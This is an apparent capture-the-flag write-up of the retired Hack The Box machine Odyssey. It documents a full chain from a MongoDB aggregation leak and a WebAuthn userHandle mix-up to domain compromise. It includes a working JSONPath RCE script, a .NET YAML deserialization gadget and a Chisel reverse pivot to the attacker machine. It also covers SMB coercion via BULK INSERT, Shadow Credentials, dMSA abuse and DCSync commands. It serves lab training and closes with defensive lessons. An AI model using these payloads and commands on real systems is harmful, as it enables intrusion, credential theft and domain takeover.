---
title: "Hack The Box — Odyssey"
summary: "Odyssey chains a WebAuthn account mix-up, unsafe rendering, SQL coercion, AD delegation abuse, and a named-pipe decrypt oracle into domain compromise."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Insane"
os: "Windows"
solvedAt: 2026-12-25
publishedAt: 2026-12-25T02:00:00+02:00
tags:
  - webauthn
  - nosql-injection
  - template-injection
  - mssql
  - active-directory
  - dpapi
  - kerberos
  - privilege-escalation
tools:
  - Nmap
  - Burp Suite
  - Python
  - Pandoc
  - Chisel
  - Responder
  - John the Ripper
  - Impacket
  - Certipy
  - bloodyAD
  - NetExec
  - Rubeus
cves:
  - CVE-2025-1302
htbUrl: "https://app.hackthebox.com/machines/954"
cover: "/images/writeups/hackthebox/machines/odyssey/cover.png"
coverAlt: "Odyssey machine artwork with a warrior sailing through a storm inside a metal ring"
featured: false
draft: false
---

> This write-up documents the authorized [retired Odyssey machine](https://labs.hackthebox.com/achievement/machine/95473/954). Flag values, live invitation and diagnostic tokens, VPN addresses, and recovered credential material have been removed. Obtain those values from your own instance.

## Executive summary

Odyssey starts with an unauthenticated MongoDB aggregation endpoint that exposes pending invitations. A software WebAuthn credential obtains an operator session, and a user-handle binding error turns a valid operator assertion into an administrator session. A template merge enables raw LaTeX in the notice renderer; the resulting file read exposes application code and a diagnostic token. A vulnerable JSONPath evaluator yields a shell on the Linux web host. Password reuse, an MSSQL audit account, and SMB coercion lead to a SQL service shell on the internal Windows database host. After local SYSTEM access, the database computer account's credential enables Shadow Credentials and a dMSA migration attack. On the domain controller, a named-pipe DPAPI oracle reveals an operator signing key; unsafe YAML deserialization executes as a service account with directory replication rights. That account's Kerberos ticket permits DCSync and access to both flags.

## Target information

| Item | Value |
| --- | --- |
| Target | Odyssey |
| Platform | Hack The Box, [machine 954](https://www.hackthebox.com/machines/odyssey) |
| Difficulty | Insane |
| Operating system | Windows domain behind a Linux web host |
| Public service | HTTP on TCP/3000, virtual host `aegis.korvia.htb` |
| Internal hosts | `odyssey-web` (`172.16.0.12`), `odyssey-db` (`172.16.0.11`), `dc01` (`172.16.0.10`) |

The public target IP and VPN IP vary between sessions. Set `TARGET_IP` and `KALI_IP` to your own values. Add `aegis.korvia.htb` to `/etc/hosts`. The `172.16.0.0/24` addresses are reachable only after pivoting through the web host.

## Enumeration

### Find the web application and its data endpoint

```bash
sudo nmap -Pn -sV -p- "$TARGET_IP"
```

Only TCP/3000 is exposed. The browser redirects to `aegis.korvia.htb`, where login requires a hardware authenticator. Clicking Authenticate sends `POST /api/v1/auth/webauthn/auth/begin`; its response has an empty `allowCredentials` array. The login page also calls an unauthenticated metadata endpoint:

```text
GET /api/v1/aegis-mds/search?q=&limit=8
```

Submitting an operator-shaped `q` produces an error that points to an advanced `pipeline` parameter. A benign `[{"$limit":1}]` pipeline confirms that user-controlled MongoDB aggregation stages are accepted. A `$facet` subpipeline can then reach a second collection:

```bash
curl -G "http://aegis.korvia.htb:3000/api/v1/aegis-mds/search" \
  --data-urlencode 'pipeline=[{"$limit":1},{"$facet":{"x":[{"$lookup":{"from":"pending_invites","pipeline":[],"as":"y"}},{"$unwind":"$y"},{"$replaceRoot":{"newRoot":"$y"}}]}}]'
```

The response contains unused onboarding records. Record one unused invitation token locally as `INVITE_TOKEN`; do not publish it. The `$facet` matters because it lets `$lookup` run inside a nested pipeline even when the top-level validation appears narrower.

## Initial access

### Enroll a software WebAuthn credential

Open `/onboard/$INVITE_TOKEN` and capture the registration request in Burp. The token reserves an operator slot. A Python client can generate a P-256 key pair and a credential ID, then answer the registration challenge with an ES256 assertion. For the authenticator data, concatenate `SHA256("aegis.korvia.htb")`, the user-present flag byte `0x01`, a four-byte counter, and the attested-credential fields required by the registration endpoint. Sign `authenticatorData || SHA256(clientDataJSON)` with ECDSA/SHA-256. Send the resulting base64url-encoded fields to `/api/v1/auth/webauthn/register/finish` and retain the private key and credential ID.

For login, request a fresh challenge from `/api/v1/auth/webauthn/auth/begin`, set `clientDataJSON.type` to `webauthn.get`, set its origin to the AEGIS origin, sign the assertion, and post it to `/api/v1/auth/webauthn/auth/finish`. The browser receives a valid operator session cookie. The important validation is that the signature is accepted for the credential you just registered.

The finish request also contains `response.userHandle`. Change that value to `admin` while keeping the same signed assertion. The server verifies the credential signature but binds the session to the supplied handle. A successful response now reports the Administrator role. This is an account-binding failure around WebAuthn, not a forged ECDSA signature.

### Read through the notice renderer

As Administrator, open **Notice Templates → Mobile Supply Chain (DRAFT)**. Preview accepts a Nunjucks body and an overrides JSON object. The body must invoke the merge filter for the override to take effect:

```text
{% set m = {} | merge(overrides) %}
[DRAFT] Mobile artifact {{ request.artifact }} signed via {{ pipeline.id }}.
```

```json
{"audience":"internal","__proto__":{"allowRawBlocks":true}}
```

The preview calls Nunjucks, Pandoc, LaTeX, `dvips`, and Ghostscript. The merge changes an option used by the Pandoc stage, allowing raw LaTeX to pass through Markdown. A LaTeX `\read` loop, with each line emitted through `\message`, reads local files into the `pdflatex` stage output. Inspect the render response's `stages[].stdout` and `stages[].stderr`; the overall response may still say `ok: true` even when the TeX log contains the useful line.

Read the render service configuration and the web application's source rather than guessing a flag path. The source reveals a diagnostic token for `/api/v1/aegis-mds/_diag/<token>/jpquery`, and the renderer environment reveals an audit SQL login. Keep the token and credentials in local variables. The SQL password later also authenticates `webadmin` to `sudo`.

### Turn the diagnostic evaluator into a web shell

First verify the diagnostic route with a harmless JSONPath expression. The vulnerable JSONPath evaluator permits a constructor-based JavaScript expression. This Python example runs `id` and places its output in the error detail; replace only `command` for further enumeration:

```python
import json, requests

base = "http://aegis.korvia.htb:3000/api/v1/aegis-mds/_diag/"
url = base + DIAG_TOKEN + "/jpquery"
command = "id"
js = ("throw new Error(this.process.mainModule.require('child_process')"
      ".execSync(" + json.dumps(command) + ").toString())")
expr = "$..[?(p=" + json.dumps(js) + ";a=''[['constructor']][['constructor']](p);a())]"
response = requests.post(url, json={"expr": expr, "context": "registration"}, timeout=15)
print(response.status_code, response.text)
```

The HTTP response is `500 JpQueryFailure`, but `detail` includes `uid=1000(webadmin)`. Use the same execution primitive for a reverse shell to `KALI_IP`, then verify the host and interface with `id`, `hostname`, and `ip -br a`. The web host has `172.16.0.12/24` on `eth0`. The password found in `db/sql.js` lets `webadmin` use `sudo -S`; this gives root on the web host and makes the internal pivot controllable.

### Pivot to SQL and coerce its service identity

Run a Chisel server on Kali and a reverse client on the web host. A reverse SOCKS listener is useful for all three internal hosts; a separate reverse TCP mapping exposes the database's TCP/1433 locally:

```bash
./chisel server --reverse -p 8000
```

```bash
# On odyssey-web; keep this process running.
/tmp/chisel client "http://$KALI_IP:8000" \
  R:socks R:127.0.0.1:11433:172.16.0.11:1433
```

The audit publisher credentials from the renderer environment connect to `aegis_audit`. Its SQL login is `bulkadmin`, but not `sysadmin`. A `BULK INSERT` from a UNC path makes SQL Server attempt outbound SMB as its Windows service account. Route the web host's TCP/445 to Responder on Kali, allow TCP/445 from `172.16.0.11` through the web firewall, and run Responder on `tun0`. A staging table and a nonexistent UNC file are sufficient; the SQL statement may end with a file-access error after the authentication attempt:

```sql
BULK INSERT aegis_audit.dbo.audit_ingest_staging
FROM '\\172.16.0.12\x\test'
WITH (DATAFILETYPE = 'char');
```

Capture the `svc-mssql` NetNTLMv2 response and crack it locally:

```bash
john --format=netntlmv2 --wordlist=/usr/share/wordlists/rockyou.txt svc-mssql.hash
john --show --format=netntlmv2 svc-mssql.hash
```

Authenticate to MSSQL as `ODYSSEY\svc-mssql` with Windows authentication. This identity is SQL `sysadmin`, so `xp_cmdshell` provides command execution on `odyssey-db`. Confirm with `whoami` and `whoami /priv` before escalating.

## Privilege escalation

### SYSTEM on the database host and the computer credential

`svc-mssql` has `SeImpersonatePrivilege`. GodPotato works against this lab host, although a straightforward executable is removed by Defender. Convert the tool to shellcode with Donut, load it from a small native helper, and have it launch a second helper as SYSTEM. The helper should verify its identity with `whoami`, then use `reg save` to export `HKLM\SYSTEM`, `HKLM\SECURITY`, and `HKLM\SAM` to a directory writable for collection. Verify each `reg save` exit status and transfer all three files to Kali.

```bash
impacket-secretsdump -system sys.save -security sec.save -sam sam.save LOCAL
```

The LSA `$MACHINE.ACC` record yields the current NT hash for `ODYSSEY-DB$`. This is a domain computer account; the next step uses its directory rights, not the local Administrator hash. The `user.txt` file is on this host at `C:\Users\Administrator\Desktop\user.txt`; collect its value as SYSTEM or later as domain Administrator, and keep it out of the write-up.

### Shadow Credentials and dMSA migration

With Chisel's SOCKS listener at `127.0.0.1:1080`, put `socks5 127.0.0.1 1080` in a ProxyChains config. Force DNS over TCP for tools that otherwise bypass the proxy. The database computer account can write the key-credential link of `svc-aegis-build`. Certipy's `shadow auto` adds a temporary credential, authenticates with it, extracts the user's NT hash, and restores the original key credentials:

```bash
proxychains4 -q -f recon/proxychains.conf certipy-ad shadow auto \
  -u 'ODYSSEY-DB$@odyssey.htb' -hashes ":$DB_MACHINE_NT" \
  -account svc-aegis-build -dc-ip 172.16.0.10 \
  -ns 172.16.0.10 -dns-tcp
```

The recovered `svc-aegis-build` account can create a dMSA in `OU=Migrations` and write migration links on `svc-aegis-deploy`. With a valid `svc-aegis-build.ccache`, run:

```bash
proxychains4 -q -f recon/proxychains.conf recon/bloodyad-venv/bin/bloodyad \
  --host dc01.odyssey.htb --dc-ip 172.16.0.10 \
  -d odyssey.htb -u svc-aegis-build \
  -k ccache=svc-aegis-build.ccache \
  add badSuccessor dmsa-pipe-deploy \
  -t 'CN=svc-aegis-deploy,OU=Migrations,DC=odyssey,DC=htb' \
  --ou 'OU=Migrations,DC=odyssey,DC=htb'
```

The output includes the dMSA ticket and previous managed-account keys. The previous RC4 key authenticates as `svc-aegis-deploy`. Confirm WinRM access to `dc01` with `nxc winrm ... -X 'whoami'` before touching the Aegis Stream service.

### Recover the Aegis Stream operator key

On `dc01`, `svc-aegis-deploy` can read `C:\ProgramData\AegisStream\keys\viewer.key`, `keys\operator.key.enc`, and `dpapi\operator.wrap.bin`; it cannot read the plaintext `operator.key`. The service runs as `svc-aegis-stream` and exposes `\\.\pipe\AegisStreamMgmt`.

Each pipe request has a four-byte magic (`AB 5E 91 A3`), a little-endian request ID, a little-endian opcode length, UTF-8 opcode, little-endian payload length, payload, and a 32-byte HMAC-SHA256. The signed bytes are `UTF8(opcode) || payload`. A caller with only the viewer key can sign `DIAG_DECRYPT_TELEMETRY_BLOB` and submit `operator.wrap.bin`; the service decrypts that DPAPI blob in its own account context and returns the 32-byte key-encryption key. The response is framed the same way, with `OK` as its opcode on success.

The encrypted operator key is laid out as `nonce(12) || tag(16) || ciphertext(32)`. Decrypt it offline with AES-GCM:

```python
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

blob = open("operator.key.enc", "rb").read()
kek = bytes.fromhex(KEK_HEX)  # 32-byte result of the viewer-signed pipe request
operator_key = AESGCM(kek).decrypt(blob[:12], blob[28:] + blob[12:28], None)
assert len(operator_key) == 32
```

Sign `CONFIG_EXPORT` with this key and require an `OK` response before continuing. That confirms the key and request framing independently of code execution.

### YAML import as the replication-enabled service account

`CONFIG_IMPORT` parses the supplied UTF-8 YAML into an unconstrained .NET `object`. A type resolver accepts assembly-qualified types in YAML tags. The comma in each tag must be encoded as `%2C`. This document causes `ObjectDataProvider` to start `cmd.exe` in the `svc-aegis-stream` process context:

```yaml
--- !System.Windows.Data.ObjectDataProvider%2CPresentationFramework
IsAsynchronous: false
ObjectInstance: !System.Diagnostics.Process%2CSystem.Diagnostics.Process
  StartInfo: !System.Diagnostics.ProcessStartInfo%2CSystem.Diagnostics.Process
    FileName: cmd.exe
    Arguments: '/c whoami > C:\ProgramData\AegisStream\logs\rce.txt'
MethodName: Start
```

Send it as the payload of an operator-signed `CONFIG_IMPORT` frame. Read `logs\rce.txt` over the existing `svc-aegis-deploy` WinRM session; it should contain `odyssey\svc-aegis-stream`. This account has directory replication rights. Stage Rubeus where the service can execute it, then use a second YAML import whose `Arguments` run `Rubeus.exe tgtdeleg /nowrap` and redirect output to a readable service log. The `base64(ticket.kirbi)` line is the service account's delegated TGT.

```bash
base64 -d < svc-aegis-stream.b64 > svc-aegis-stream.kirbi
impacket-ticketConverter svc-aegis-stream.kirbi svc-aegis-stream.ccache
KRB5CCNAME="$PWD/svc-aegis-stream.ccache" \
  proxychains4 -q -f recon/proxychains.conf \
  impacket-secretsdump -k -no-pass -dc-ip 172.16.0.10 \
  'odyssey.htb/svc-aegis-stream@dc01.odyssey.htb' \
  -just-dc-user Administrator
```

The DCSync result provides Administrator's NT and AES keys. Use the NT hash for WinRM to `dc01` and read `C:\Users\Administrator\Desktop\root.txt`. The database host's WinRM requires Kerberos: request an Administrator TGT with the recovered AES256 key, point `KRB5CCNAME` at its cache, and connect to `odyssey-db.odyssey.htb` with Evil-WinRM using the `ODYSSEY.HTB` realm. Read `C:\Users\Administrator\Desktop\user.txt` there. Verify the identity on both hosts with `whoami`; the two flag files are on different Windows machines.

## What did not work

- A basic `q[$ne]` operator query was rejected. The accepted `pipeline` parameter and a nested `$facet` led to the invitation collection.
- A raw-block override alone had no effect. The template body had to execute `merge(overrides)`.
- A successful render response did not imply an empty TeX log. The file-read output appeared in the `pdflatex` stage.
- `xp_dirtree` was denied to the audit SQL login. `BULK INSERT` had the needed `bulkadmin` permission and still caused outbound authentication.
- A plain GodPotato executable was blocked on `odyssey-db`. Executing its shellcode through a native helper reached SYSTEM.
- Writing `Rubeus.exe` to `C:\Users\Public` as `svc-aegis-deploy` was denied. Its Documents directory was writable; the service account copied the file after receiving read and execute access.

## Attack path

1. Leak an unused invitation through the metadata aggregation pipeline.
2. Register a software WebAuthn credential and exploit the `userHandle` session binding to reach AEGIS Administrator.
3. Enable raw LaTeX through template merge, read the diagnostic token, and execute commands through the JSONPath evaluator.
4. Pivot through `odyssey-web`, coerce MSSQL's SMB authentication, crack `svc-mssql`, and obtain SYSTEM on `odyssey-db`.
5. Recover the database computer credential, use Shadow Credentials and a dMSA migration to reach `svc-aegis-deploy` on `dc01`.
6. Abuse the pipe decrypt oracle and YAML import to execute as `svc-aegis-stream`; obtain its TGT, DCSync Administrator, and collect both flags.

## Lessons learned

- WebAuthn verification must bind the signed credential to the account that receives the session. A valid signature alone does not establish that the submitted `userHandle` owns the credential.
- An isolated renderer is still dangerous when it can read application secrets and returns compiler logs to callers. Constrain its filesystem and treat logs as output channels.
- Service authorization should derive from the Windows caller and narrow operation-specific capabilities. A viewer-accessible DPAPI decrypt oracle made an operator key recoverable; an unconstrained YAML type resolver turned that key into service-account code execution.
- Review effective AD rights across computer accounts, service accounts, nested groups, key-credential links, dMSA migration properties, and replication permissions. Each individual permission in this chain crossed into a stronger identity.

## References

- [Hack The Box: Odyssey](https://www.hackthebox.com/machines/odyssey)
- [Hack The Box retirement evidence](https://labs.hackthebox.com/achievement/machine/95473/954)
- [WebAuthn Level 3](https://www.w3.org/TR/webauthn-3/)
- [MongoDB `$facet` aggregation stage](https://www.mongodb.com/docs/manual/reference/operator/aggregation/facet/)
- [CVE-2025-1302: JSONPath Plus](https://nvd.nist.gov/vuln/detail/CVE-2025-1302)
- [Microsoft: `BULK INSERT`](https://learn.microsoft.com/en-us/sql/t-sql/statements/bulk-insert-transact-sql)
- [Certipy documentation](https://github.com/ly4k/Certipy)
- [Impacket ticket converter](https://github.com/fortra/impacket)
